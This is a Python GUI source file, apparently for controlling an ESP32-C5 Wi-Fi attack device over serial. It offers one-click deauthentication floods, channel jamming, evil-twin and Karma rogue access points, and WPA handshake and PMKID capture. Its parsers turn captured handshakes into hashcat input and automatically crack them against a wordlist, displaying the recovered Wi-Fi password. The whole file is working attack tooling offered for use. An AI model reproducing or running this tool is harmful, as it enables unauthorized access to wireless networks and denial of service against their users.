#!/usr/bin/env python3
"""
C5 Terminal — GUI app giao tiếp với ESP32-C5 qua USB Serial.
Features:
  - Dark terminal với màu ANSI
  - Auto-detect serial port
  - Gửi lệnh trực tiếp
  - Auto-detect handshake/PMKID và chạy hashcat
  - Lưu lịch sử lệnh (↑↓)
  - Quick-command buttons

Install: pip install pyserial
Run:     python c5_terminal.py
"""

import os
import re
import sys
import queue
import threading
import time
import subprocess
import tempfile
import tkinter as tk
from tkinter import ttk, scrolledtext, filedialog, messagebox

try:
    import serial
    import serial.tools.list_ports
except ImportError:
    import subprocess as _sp
    _sp.check_call([sys.executable, "-m", "pip", "install", "pyserial"])
    import serial
    import serial.tools.list_ports

# ── Config ────────────────────────────────────────────────────────────────────
BAUD       = 115200
BG         = "#1e1e1e"
BG2        = "#252526"
BG3        = "#2d2d30"
FG         = "#d4d4d4"
ACCENT     = "#007acc"
GREEN      = "#4ec9b0"
RED        = "#f44747"
YELLOW     = "#dcdcaa"
CYAN       = "#9cdcfe"
MAGENTA    = "#c586c0"
WHITE      = "#ffffff"
GRAY       = "#6a6a6a"
FONT_MONO  = ("Consolas", 10)
FONT_UI    = ("Segoe UI", 9)

HASHCAT_DEFAULT = r"D:\hashcat-8.1.0\hashcat.exe"  # adjust to your path
WORDLIST_DEFAULT = ""

# ANSI → tkinter tag mapping
ANSI_MAP = {
    "31": "ansi_red",
    "32": "ansi_green",
    "33": "ansi_yellow",
    "34": "ansi_blue",
    "35": "ansi_magenta",
    "36": "ansi_cyan",
    "37": "ansi_white",
    "1":  "ansi_bright",
}

# ── Handshake / PMKID parsers (same logic as serial_crack.py) ─────────────────

class HandshakeCollector:
    """
    Collects handshake data from C5 Serial output.
    Firmware emits WPA*01*...*** (hc22000 handshake format, NOT PMKID).
    Format: WPA*01*MIC*BSSID*CLIENT*SSID*ANONCE*EAPOL*SNONCE***
    PMKID:  WPA*02*PMKID*BSSID*CLIENT*SSID***
    """
    def __init__(self):
        self.reset()

    def reset(self):
        self.bssid   = None
        self.client  = None
        self.ssid    = None
        self.anonce  = None
        self.snonce  = None
        self.mic     = None
        self.eapol2  = None
        self.hc22000 = None
        self.complete = False
        self.error   = None

    def feed(self, line: str) -> bool:
        line = re.sub(r'\033\[[0-9;]*m', '', line).strip()

        # Primary: firmware prints [HS22000] WPA*01*...*** (handshake)
        # or [HS22000] WPA*02*...*** (PMKID, rare)
        m = re.search(r'\[HS22000\]\s*(WPA\*\d\d\*[^\s]+)', line)
        if m and not self.complete:
            raw = m.group(1).strip()

            parts = raw.split('*')
            # WPA*02*MIC*BSSID*CLIENT*SSID*ANONCE*EAPOL*MESSAGEPAIR  → 9 parts (EAPOL handshake)
            # WPA*01*PMKID*BSSID*CLIENT*SSID***                       → 7+ parts (PMKID)
            if len(parts) < 7:
                self.error = f"Too few fields: {len(parts)}"
                return False

            version = parts[1]
            if version == '02':
                # EAPOL handshake: WPA*02*MIC*BSSID*CLIENT*SSID*ANONCE*EAPOL*MESSAGEPAIR
                if len(parts) < 9:
                    self.error = f"EAPOL needs ≥9 parts, got {len(parts)}"
                    return False
                self.mic     = parts[2]
                self.bssid   = parts[3]
                self.client  = parts[4]
                self.ssid    = parts[5]
                self.anonce  = parts[6]
                self.eapol2  = parts[7]
                self.snonce  = ''
                self.hc22000 = raw   # use firmware line verbatim
                self.complete = True
                return True
            elif version == '01':
                # PMKID: WPA*01*PMKID*BSSID*CLIENT*SSID***
                self.mic     = parts[2]   # PMKID field
                self.bssid   = parts[3]
                self.client  = parts[4]
                self.ssid    = parts[5]
                self.hc22000 = raw
                self.complete = True
                return True
            else:
                self.error = f"Unknown version: {version}"
                return False

        # Fallback: collect individual fields line-by-line
        m = re.search(r'\[hs\] BSSID\s*:\s*([0-9A-Fa-f:]{17})', line)
        if m: self.bssid = m.group(1).replace(':','').lower()

        m = re.search(r'\[hs\] Client\s*:\s*([0-9A-Fa-f:]{17})', line)
        if m: self.client = m.group(1).replace(':','').lower()

        m = re.search(r'\[hs\] SSID\s*:\s*(.+)', line)
        if m:
            s = m.group(1).strip()
            self.ssid = '' if s == '(hidden)' else s.encode().hex()

        m = re.search(r'\[hs\] ANonce\s*:\s*([0-9A-Fa-f]{64})', line)
        if m: self.anonce = m.group(1).lower()

        m = re.search(r'\[hs\] SNonce\s*:\s*([0-9A-Fa-f]{64})', line)
        if m:
            sn = m.group(1).lower()
            # Reject SNonce=0 (M4 misidentified as M2)
            if sn != '0' * 64:
                self.snonce = sn

        m = re.search(r'\[hs\] MIC\s*:\s*([0-9A-Fa-f]{32})', line)
        if m:
            self.mic = m.group(1).lower()

        m = re.search(r'\[hs\] EAPOL2\s*:\s*([0-9A-Fa-f]+)', line)
        if m: self.eapol2 = m.group(1).lower()

        # Build hc22000 when all fields valid (fallback: firmware line not received)
        # Reject zero-value fields — firmware may emit zeros for empty sessions
        def _nonzero(h): return h and h.strip('0') != ''
        if all([self.bssid, self.client, self.anonce,
                self.mic, self.eapol2]) and not self.complete:
            if not (_nonzero(self.bssid) and _nonzero(self.anonce) and _nonzero(self.mic)):
                return False
            ssid_hex = self.ssid or ""
            self.hc22000 = (
                f"WPA*02*{self.mic}*{self.bssid}*{self.client}*"
                f"{ssid_hex}*{self.anonce}*{self.eapol2}*02"
            )
            self.complete = True
            return True

        return False


class PmkidCollector:
    def __init__(self):
        self.reset()

    def reset(self):
        self.pmkid = self.bssid = self.client = self.ssid = None
        self.complete = False

    def feed(self, line):
        line = re.sub(r'\033\[[0-9;]*m', '', line).strip()
        m = re.search(r'\[hs\] hashcat:\s*([0-9a-f]+)\*([0-9a-f]+)\*([0-9a-f]+)\*([0-9a-f]*)', line)
        if m:
            self.pmkid  = m.group(1)
            self.bssid  = m.group(2)
            self.client = m.group(3)
            self.ssid   = m.group(4)
            if not self.complete:
                self.complete = True
                return True
        return False


# ── Main App ──────────────────────────────────────────────────────────────────

class C5Terminal(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("C5 Terminal")
        self.geometry("1100x700")
        self.minsize(800, 500)
        self.configure(bg=BG)

        self._serial    = None
        self._rx_queue  = queue.Queue()
        self._tx_queue  = queue.Queue()
        self._rx_thread = None
        self._tx_thread = None
        self._running   = False

        self._cmd_history = []
        self._hist_idx    = -1

        self._hs_col  = HandshakeCollector()
        self._pm_col  = PmkidCollector()
        self._wordlist = WORDLIST_DEFAULT
        self._hashcat  = HASHCAT_DEFAULT

        self._build_ui()
        self._refresh_ports()
        self.after(100, self._drain_rx)

    # ── UI ──────────────────────────────────────────────────────────────────

    def _build_ui(self):
        # Top bar: port selector + connect
        top = tk.Frame(self, bg=BG2, padx=6, pady=4)
        top.pack(fill=tk.X, side=tk.TOP)

        tk.Label(top, text="Port:", bg=BG2, fg=FG, font=FONT_UI).pack(side=tk.LEFT)
        self._port_var = tk.StringVar()
        self._port_cb  = ttk.Combobox(top, textvariable=self._port_var,
                                       width=14, font=FONT_UI, state="readonly")
        self._port_cb.pack(side=tk.LEFT, padx=(2,6))

        tk.Button(top, text="⟳", bg=BG3, fg=FG, bd=0, padx=4,
                  command=self._refresh_ports, font=FONT_UI).pack(side=tk.LEFT)

        self._conn_btn = tk.Button(top, text="Connect", bg=ACCENT, fg=WHITE,
                                    bd=0, padx=10, font=FONT_UI,
                                    command=self._toggle_connect)
        self._conn_btn.pack(side=tk.LEFT, padx=(6,0))

        self._status_lbl = tk.Label(top, text="● Disconnected",
                                     bg=BG2, fg=GRAY, font=FONT_UI)
        self._status_lbl.pack(side=tk.LEFT, padx=8)

        # Hashcat config
        tk.Label(top, text="Wordlist:", bg=BG2, fg=FG, font=FONT_UI).pack(side=tk.LEFT, padx=(20,2))
        self._wl_var = tk.StringVar(value=self._wordlist)
        tk.Entry(top, textvariable=self._wl_var, width=22, bg=BG3, fg=FG,
                 insertbackground=FG, bd=0, font=FONT_UI).pack(side=tk.LEFT)
        tk.Button(top, text="…", bg=BG3, fg=FG, bd=0, padx=4,
                  command=self._browse_wordlist, font=FONT_UI).pack(side=tk.LEFT, padx=2)

        # Main area: terminal + sidebar
        main = tk.Frame(self, bg=BG)
        main.pack(fill=tk.BOTH, expand=True)

        # Quick-command sidebar
        sidebar = tk.Frame(main, bg=BG2, width=180, padx=4, pady=4)
        sidebar.pack(side=tk.RIGHT, fill=tk.Y)
        sidebar.pack_propagate(False)

        tk.Label(sidebar, text="Quick Commands", bg=BG2, fg=CYAN,
                 font=FONT_UI).pack(pady=(4,2))

        QUICK_CMDS = [
            ("Scan",             "scan"),
            ("Status",           "status"),
            ("Handshake (all)", "handshake 00:00:00:00:00:00 all 60"),
            ("HS Stop",         "handshakestop"),
            ("PMKID capture",   "handshake 00:00:00:00:00:00 1 30"),
            ("Deauth flood 2.4","deauthflood 2.4G"),
            ("Deauth flood 5G", "deauthflood 5G"),
            ("Flood stop",      "deauthfloodstop"),
            ("Probe sniff ch1", "probe 1"),
            ("Probe stop",      "probestop"),
            ("Sniff ch6",       "sniff 6 0"),
            ("Sniff stop",      "sniffstop"),
            ("Jam ch6",         "jam 6"),
            ("Jam stop",        "jamstop"),
            ("Channel scan",    "chscan 20"),
            ("AP Finger ch6",   "apfinger 6 15"),
            ("Evil WiFi",       "evil FreeWifi"),
            ("Evil stop",       "evilstop"),
            ("Karma",           "karma"),
            ("Karma stop",      "karmastop"),
            ("Help",            "help"),
            ("Ping",            "ping"),
            ("Reset C5",        "reset"),
        ]

        canvas = tk.Canvas(sidebar, bg=BG2, highlightthickness=0)
        scrollbar = ttk.Scrollbar(sidebar, orient="vertical", command=canvas.yview)
        btn_frame = tk.Frame(canvas, bg=BG2)
        btn_frame.bind("<Configure>", lambda e: canvas.configure(
            scrollregion=canvas.bbox("all")))
        canvas.create_window((0,0), window=btn_frame, anchor="nw")
        canvas.configure(yscrollcommand=scrollbar.set)
        canvas.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        scrollbar.pack(side=tk.RIGHT, fill=tk.Y)

        for label, cmd in QUICK_CMDS:
            b = tk.Button(btn_frame, text=label, bg=BG3, fg=FG, bd=0,
                          font=FONT_UI, anchor="w", padx=6, pady=2,
                          activebackground=ACCENT, activeforeground=WHITE,
                          command=lambda c=cmd: self._send_cmd(c))
            b.pack(fill=tk.X, pady=1)

        # Terminal output
        term_frame = tk.Frame(main, bg=BG)
        term_frame.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)

        self._term = scrolledtext.ScrolledText(
            term_frame, bg=BG, fg=FG, font=FONT_MONO,
            insertbackground=FG, bd=0, padx=6, pady=4,
            wrap=tk.WORD, state=tk.DISABLED
        )
        self._term.pack(fill=tk.BOTH, expand=True)
        self._setup_tags()

        # Input bar
        inp_frame = tk.Frame(term_frame, bg=BG3, padx=4, pady=4)
        inp_frame.pack(fill=tk.X, side=tk.BOTTOM)

        tk.Label(inp_frame, text=">", bg=BG3, fg=ACCENT,
                 font=FONT_MONO).pack(side=tk.LEFT)
        self._input = tk.Entry(inp_frame, bg=BG3, fg=WHITE, insertbackground=WHITE,
                                bd=0, font=FONT_MONO)
        self._input.pack(side=tk.LEFT, fill=tk.X, expand=True, padx=4)
        self._input.bind("<Return>",    self._on_enter)
        self._input.bind("<Up>",        self._hist_prev)
        self._input.bind("<Down>",      self._hist_next)
        self._input.bind("<Tab>",       self._autocomplete)
        self._input.focus()

        tk.Button(inp_frame, text="Send", bg=ACCENT, fg=WHITE, bd=0, padx=10,
                  font=FONT_UI, command=lambda: self._on_enter(None)).pack(side=tk.RIGHT)

        # Status bar
        self._statusbar = tk.Label(self, text="Ready", bg=BG3, fg=GRAY,
                                    font=FONT_UI, anchor="w", padx=6)
        self._statusbar.pack(fill=tk.X, side=tk.BOTTOM)

        self.protocol("WM_DELETE_WINDOW", self._on_close)

    def _setup_tags(self):
        self._term.tag_configure("ansi_red",     foreground="#f44747")
        self._term.tag_configure("ansi_green",   foreground="#4ec9b0")
        self._term.tag_configure("ansi_yellow",  foreground="#dcdcaa")
        self._term.tag_configure("ansi_blue",    foreground="#569cd6")
        self._term.tag_configure("ansi_magenta", foreground="#c586c0")
        self._term.tag_configure("ansi_cyan",    foreground="#9cdcfe")
        self._term.tag_configure("ansi_white",   foreground="#ffffff")
        self._term.tag_configure("ansi_bright",  font=(FONT_MONO[0], FONT_MONO[1], "bold"))
        self._term.tag_configure("cmd_echo",     foreground=ACCENT)
        self._term.tag_configure("crack_found",  foreground=GREEN,
                                  font=(FONT_MONO[0], FONT_MONO[1], "bold"))
        self._term.tag_configure("ts",           foreground=GRAY)

    def _browse_wordlist(self):
        path = filedialog.askopenfilename(title="Select wordlist",
                                           filetypes=[("Text files", "*.txt"), ("All", "*")])
        if path:
            self._wl_var.set(path)
            self._wordlist = path

    # ── Port management ──────────────────────────────────────────────────────

    def _refresh_ports(self):
        ports = [p.device for p in serial.tools.list_ports.comports()]
        self._port_cb["values"] = ports
        if ports and not self._port_var.get():
            self._port_var.set(ports[0])

    def _toggle_connect(self):
        if self._running:
            self._disconnect()
        else:
            self._connect()

    def _connect(self):
        port = self._port_var.get()
        if not port:
            messagebox.showerror("No port", "Select a serial port first.")
            return
        try:
            self._serial  = serial.Serial(port, BAUD, timeout=0.1)
            self._running = True
            self._rx_thread = threading.Thread(target=self._rx_loop, daemon=True)
            self._tx_thread = threading.Thread(target=self._tx_loop, daemon=True)
            self._rx_thread.start()
            self._tx_thread.start()
            self._conn_btn.config(text="Disconnect", bg="#c0392b")
            self._status_lbl.config(text=f"● {port} @ {BAUD}", fg=GREEN)
            self._statusbar.config(text=f"Connected to {port}")
            self._append(f"[Connected to {port}]\n", "ansi_green")
        except Exception as e:
            messagebox.showerror("Connect failed", str(e))

    def _disconnect(self):
        self._running = False
        if self._serial:
            try: self._serial.close()
            except: pass
            self._serial = None
        self._conn_btn.config(text="Connect", bg=ACCENT)
        self._status_lbl.config(text="● Disconnected", fg=GRAY)
        self._statusbar.config(text="Disconnected")
        self._append("[Disconnected]\n", "ansi_yellow")

    # ── Serial threads ───────────────────────────────────────────────────────

    def _rx_loop(self):
        buf = b""
        while self._running and self._serial:
            try:
                chunk = self._serial.read(256)
                if chunk:
                    buf += chunk
                    while b"\n" in buf:
                        line, buf = buf.split(b"\n", 1)
                        self._rx_queue.put(line.decode("utf-8", errors="replace").rstrip())
            except Exception:
                break

    def _tx_loop(self):
        while self._running:
            try:
                cmd = self._tx_queue.get(timeout=0.1)
                if self._serial and self._serial.is_open:
                    self._serial.write((cmd + "\n").encode())
            except queue.Empty:
                pass
            except Exception:
                break

    # ── UI drain ─────────────────────────────────────────────────────────────

    def _drain_rx(self):
        limit = 50
        while limit > 0:
            try:
                line = self._rx_queue.get_nowait()
            except queue.Empty:
                break
            self._process_line(line)
            limit -= 1
        self.after(50, self._drain_rx)

    def _process_line(self, line: str):
        ts = time.strftime("%H:%M:%S")
        self._append(f"[{ts}]", "ts")
        self._append_ansi(line + "\n")

        # Feed to collectors
        if self._hs_col.feed(line):
            self._on_handshake(self._hs_col)
            self._hs_col = HandshakeCollector()
        if self._pm_col.feed(line):
            self._on_pmkid(self._pm_col)
            self._pm_col = PmkidCollector()

    def _append(self, text: str, tag: str = ""):
        self._term.configure(state=tk.NORMAL)
        if tag:
            self._term.insert(tk.END, text, tag)
        else:
            self._term.insert(tk.END, text)
        self._term.configure(state=tk.DISABLED)
        self._term.see(tk.END)

    def _append_ansi(self, text: str):
        """Parse ANSI escape codes and insert with tags."""
        self._term.configure(state=tk.NORMAL)
        # Split on ANSI sequences
        parts = re.split(r'(\033\[[0-9;]*m)', text)
        current_tags = []
        for part in parts:
            if part.startswith('\033['):
                codes = part[2:-1].split(';')
                new_tags = []
                for code in codes:
                    if code == '0' or code == '':
                        new_tags = []
                    elif code in ANSI_MAP:
                        new_tags.append(ANSI_MAP[code])
                current_tags = new_tags
            elif part:
                if current_tags:
                    self._term.insert(tk.END, part, tuple(current_tags))
                else:
                    self._term.insert(tk.END, part)
        self._term.configure(state=tk.DISABLED)
        self._term.see(tk.END)

    # ── Commands ─────────────────────────────────────────────────────────────

    def _on_enter(self, event):
        cmd = self._input.get().strip()
        if not cmd:
            return
        self._input.delete(0, tk.END)
        self._cmd_history.insert(0, cmd)
        self._hist_idx = -1
        self._send_cmd(cmd)

    def _send_cmd(self, cmd: str):
        self._input.delete(0, tk.END)
        self._input.insert(0, cmd)
        ts = time.strftime("%H:%M:%S")
        self._append(f"[{ts}]", "ts")
        self._append(f" > {cmd}\n", "cmd_echo")
        if self._running:
            self._tx_queue.put(cmd)
        else:
            self._append("[Not connected]\n", "ansi_red")
        self._input.delete(0, tk.END)

    def _hist_prev(self, event):
        if self._cmd_history:
            self._hist_idx = min(self._hist_idx + 1, len(self._cmd_history) - 1)
            self._input.delete(0, tk.END)
            self._input.insert(0, self._cmd_history[self._hist_idx])

    def _hist_next(self, event):
        self._hist_idx = max(self._hist_idx - 1, -1)
        self._input.delete(0, tk.END)
        if self._hist_idx >= 0:
            self._input.insert(0, self._cmd_history[self._hist_idx])

    def _autocomplete(self, event):
        cmds = ["scan", "connect", "disconnect", "ip", "status",
                "deauth", "deauthstop", "deauthflood", "deauthfloodstop",
                "beacon", "beaconstop", "sniff", "sniffstop",
                "handshake", "handshakestop", "probe", "probestop",
                "apfinger", "chscan", "fpstop",
                "jam", "jamall", "jamstop", "radar",
                "evil", "evilstop", "karma", "karmastop",
                "netcut", "netcutstop", "socks", "socksstop",
                "responder", "responderstop",
                "wpspixie", "wpsstop",
                "crackserver",
                "ch", "txpower", "pmftest", "ping", "reset", "help"]
        typed = self._input.get()
        matches = [c for c in cmds if c.startswith(typed)]
        if len(matches) == 1:
            self._input.delete(0, tk.END)
            self._input.insert(0, matches[0] + " ")
        elif matches:
            self._append("\n" + "  ".join(matches) + "\n", "ansi_cyan")
        return "break"

    # ── Auto-crack ───────────────────────────────────────────────────────────

    def _on_handshake(self, hs: HandshakeCollector):
        self._append("\n╔══════════════════════════════╗\n", "ansi_green")
        self._append(  "║   HANDSHAKE CAPTURED!        ║\n", "crack_found")
        self._append(  "╚══════════════════════════════╝\n", "ansi_green")
        self._append(f"  BSSID:  {hs.bssid}\n", "ansi_cyan")
        self._append(f"  Client: {hs.client}\n", "ansi_cyan")

        wl = self._wl_var.get()
        if not wl:
            self._append("  [No wordlist set — skipping hashcat]\n", "ansi_yellow")
            return

        self._append(f"  Running hashcat -m 22000...\n", "ansi_yellow")
        threading.Thread(target=self._run_hs_crack, args=(hs, wl), daemon=True).start()

    def _on_pmkid(self, pm: PmkidCollector):
        self._append("\n╔══════════════════════════════╗\n", "ansi_green")
        self._append(  "║   PMKID CAPTURED!            ║\n", "crack_found")
        self._append(  "╚══════════════════════════════╝\n", "ansi_green")
        self._append(f"  {pm.pmkid}*{pm.bssid}*{pm.client}*{pm.ssid}\n", "ansi_cyan")

        wl = self._wl_var.get()
        if not wl:
            self._append("  [No wordlist set — skipping hashcat]\n", "ansi_yellow")
            return

        self._append(f"  Running hashcat -m 16800...\n", "ansi_yellow")
        threading.Thread(target=self._run_pm_crack, args=(pm, wl), daemon=True).start()

    def _run_hs_crack(self, hs, wordlist):
        if hs.hc22000:
            # Use the ready-made hc22000 line from firmware
            self._crack_hashcat(hs.hc22000, ".hc22000", "22000", wordlist)
        elif hs.anonce and hs.mic and hs.eapol2:
            ssid_hex = hs.ssid or ""
            line = (
                f"WPA*02*{hs.mic}*{hs.bssid}*{hs.client}*"
                f"{ssid_hex}*{hs.anonce}*{hs.eapol2}*02"
            )
            self._crack_hashcat(line, ".hc22000", "22000", wordlist)
        else:
            self._rx_queue.put("\033[33m[crack] Incomplete handshake data — missing EAPOL2\033[0m")

    def _run_pm_crack(self, pm, wordlist):
        line = f"{pm.pmkid}*{pm.bssid}*{pm.client}*{pm.ssid or ''}"
        self._crack_hashcat(line, ".pmkid", "16800", wordlist)

    def _crack_hashcat(self, hash_line, suffix, mode, wordlist):
        with tempfile.NamedTemporaryFile(mode='w', suffix=suffix,
                                          delete=False, newline='\n') as f:
            f.write(hash_line + "\n")
            hfile = f.name

        potfile = hfile + ".pot"

        args = [self._hashcat, "-m", mode, "-a", "0",
                "--potfile-path", potfile,
                "--status", "--status-timer=5",
                hfile, wordlist, "-O", "-w", "3"]
        try:
            proc = subprocess.Popen(args, stdout=subprocess.PIPE,
                                    stderr=subprocess.STDOUT, text=True)
            for line in proc.stdout:
                line = line.rstrip()
                if not line:
                    continue
                # Show errors + status lines
                if any(k in line for k in ("Status", "Progress", "Recovered",
                                            "Speed", "Time.", "Session",
                                            "Hash.Mode", "Hash.Target",
                                            "error", "Error", "exception",
                                            "No hashes", "Token", "WARNING")):
                    self._rx_queue.put(f"[hashcat] {line}")
            proc.wait()

            # Read potfile for crack result
            cracked = None
            if os.path.exists(potfile):
                with open(potfile, 'r', encoding='utf-8', errors='replace') as pf:
                    for pline in pf:
                        # Format: <hash>:<password>
                        if ':' in pline:
                            cracked = pline.rsplit(':', 1)[-1].strip()
                            break
                os.unlink(potfile)

            if cracked:
                self._rx_queue.put(
                    f"\033[32m\033[1m[CRACKED] Password: {cracked}\033[0m")
                self._tx_queue.put("handshakestop")  # stop capture — no need to keep running
            else:
                self._rx_queue.put(
                    "\033[33m[hashcat] Not found in wordlist\033[0m")

        except FileNotFoundError:
            self._rx_queue.put(
                f"\033[33m[hashcat] Binary not found at '{self._hashcat}'. "
                f"Set HASHCAT_DEFAULT or edit in script.\033[0m")
        except Exception as e:
            self._rx_queue.put(f"\033[31m[hashcat] Error: {e}\033[0m")
        finally:
            try: os.unlink(hfile)
            except: pass

    # ── Misc ─────────────────────────────────────────────────────────────────

    def _on_close(self):
        self._disconnect()
        self.destroy()


# ── Entry point ───────────────────────────────────────────────────────────────

if __name__ == "__main__":
    app = C5Terminal()
    app.mainloop()
